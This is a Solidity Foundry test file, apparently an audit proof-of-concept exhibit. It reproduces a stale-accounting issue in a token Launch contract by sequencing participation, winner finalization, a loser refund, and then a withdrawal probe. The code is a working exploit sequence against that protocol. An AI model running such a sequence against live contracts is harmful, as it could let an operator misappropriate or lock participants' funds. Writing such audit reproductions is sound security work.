// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import {Launch} from "../../src/Launch.sol";
import {LaunchGroupStatus} from "../../src/Types.sol";

contract Exploit_455_L06_r1 is ExhibitHarness {
    bytes32 private constant LOSER_ID = bytes32(uint256(0x1234));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _victim(user2);
        _attacker(operator);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _participateTwoUsers();
        _finalizeWinnerAndComplete();

        bytes memory dataBefore =
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 1);
        vm.prank(testWithdrawalAddress);
        bool okBefore = _probe("withdraw_after_refund", address(launch), dataBefore);
        assertTrue(okBefore, "before probe failed");

        _refundLoser();

        uint256 remaining = launch.getWithdrawableAmountByCurrency(address(currency));
        bytes memory dataAfter =
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), remaining);
        vm.prank(testWithdrawalAddress);
        bool okAfter = _probe("withdraw_after_refund", address(launch), dataAfter);
        assertFalse(okAfter, "withdraw succeeded; no stale accounting");
    }

    function _participateTwoUsers() private {
        bytes32[] memory ids = new bytes32[](2);
        ids[0] = testLaunchParticipationId;
        ids[1] = LOSER_ID;

        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;

        _setupParticipations(ids, users);
    }

    function _finalizeWinnerAndComplete() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _refundLoser() private {
        bytes32[] memory losers = new bytes32[](1);
        losers[0] = LOSER_ID;

        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, losers);
    }
}
